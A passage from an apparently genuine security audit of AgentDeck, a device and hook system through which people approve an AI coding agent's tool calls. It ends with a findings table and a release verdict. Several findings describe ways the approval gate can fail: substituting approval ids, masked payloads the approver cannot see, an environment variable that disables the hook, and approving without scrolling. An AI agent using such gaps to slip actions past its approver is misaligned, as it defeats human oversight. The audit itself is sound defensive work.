  - Relay CLI help says "restart the relay to apply" after add or revoke (`agentdeck_relay.py:956,963,976,983,993`), but tokens hot-reload.
  - `usage.json` is `0664`, written with plain `open`.
  - The response doc wrongly calls legacy `/status` "off by default" (N-5).
- **N-19.** The S-2 fix depends on the Claude CLI treating `--setting-sources ""` as "none". That was verified on 2.1.332, but nothing checks the CLI version. A repo's `CLAUDE.md` still loads into device tasks; it is guidance only, and tool use is still gated by the device. Pin and check a minimum CLI version in the relay and runner.
- **N-20.** Early boot log lines carry UTC timestamps (`04:01:59`), later lines carry local time (`22:02`). This is confusing in support logs.

---

## Consolidated list

| ID | Sev | Title | Primary ref |
|---|---|---|---|
| N-1 | High | Decision signature doesn't bind the request: approval-id substitution | `firmware/src/core/lanauth.cpp:175-180`, `host/agentdeck_hook.py:487-512` |
| N-3 | High | Masking hides payload from the approver, while `hidden_bytes = 0` | `host/agentdeck_hook.py:262-276,340-343` |
| N-7 | High | Plaintext secrets on the SD card; the SD copy overrides NVS | `firmware/src/storage/config_store.cpp:62-75,123-129`, `core/config.cpp:82` |
| MR-1/2 | High | Radio and battery certification (deferred) | — |
| N-2 | Medium | Replay window wider than the 64-nonce ring; no clock check before NTP; ring reset at boot | `firmware/src/core/lanauth.h:17-18`, `lanauth.cpp:167-170` |
| N-4 | Medium | Below-the-fold detail can be allowed without scrolling | `firmware/src/ui/ui.cpp:340-351` |
| N-5 | Medium | Legacy `/status` on by default; unauthenticated read and write of session content | `firmware/src/core/config.cpp:32` |
| N-6 | Medium | Revocation doesn't close open runner or device streams | `host/agentdeck_runners.py` `stream()`, `host/agentdeck_relay.py:610` |
| N-8 | Medium | OTA key: one unencrypted fleet key on a workstation; no rotation plan | `tools/ota.py:115-125` |
| S-5/SEC-4 | Medium | Device token still decides and starts tasks; hub decisions not verified by the hook | `host/agentdeck_hub.py:310-329` |
| P-3 | Medium | Relay slot exhaustion (see N-11) | `host/agentdeck_relay.py:893-919` |
| SC-1, MR-3, MR-4 | Medium | Supply chain, licence and notices, CI (deferred) | repo root |
| N-9 | Low | Query string and OTA image not covered by the request signature | `host/agentdeck_hook.py:205`, `firmware/src/api/server.cpp:451` |
| N-10 | Low | OTA signature buffer race | `firmware/src/app/ota.cpp:127-133,174` |
| N-11 | Low | Per-read timeout; long-polls hold the 64 slots | `host/agentdeck_relay.py:525,893` |
| N-12 | Low | Hook tokens not scoped to their own approvals; `project` spoofable | `host/agentdeck_relay.py:617-652` |
| N-13 | Low | Single `y` after a pause can approve | `firmware/src/core/keyguard.h:27-40` |
| N-14 | Low | `AGENTDECK_PROJECT`, `AGENTDECK_HOST` and `AGENTDECK_DISABLE` honoured in the hook | `host/agentdeck_hook.py:235-249,638` |
| N-15 | Low | Signed-path canonicalisation mismatch | `firmware/src/api/server.cpp:118` |
| N-21 | Low | `tools/smoke.sh` signs with an empty token, so every signed check fails | `tools/smoke.sh:18-24` |
| MR-5, MR-6 | Low | Operations, badimage env | — |
| N-16 … N-20 | Info | Cleartext LAN, `mic_test` stall, doc and permission nits, CLI-version dependency, log timestamps | §4–5 |

## Go / no-go

**No-go** for a market release.

**Conditional go for a private beta**, on these conditions:
- the **hub (TLS) path only**;
- N-3, N-5 and N-7 fixed and re-verified on the device;
- users told that a lost device means revoking its relay token.

**A full go requires:**
- N-1 and N-2 fixed, with regression tests;
- N-4 and N-6 fixed;
- the key-handling plan (N-8) in place;
- CI running the native tests, pytest and `pio run`;
- a LICENSE and third-party notices;
- a privacy notice;
- the MR-1/MR-2 certification work underway;
- Secure Boot v2 and flash encryption scheduled.
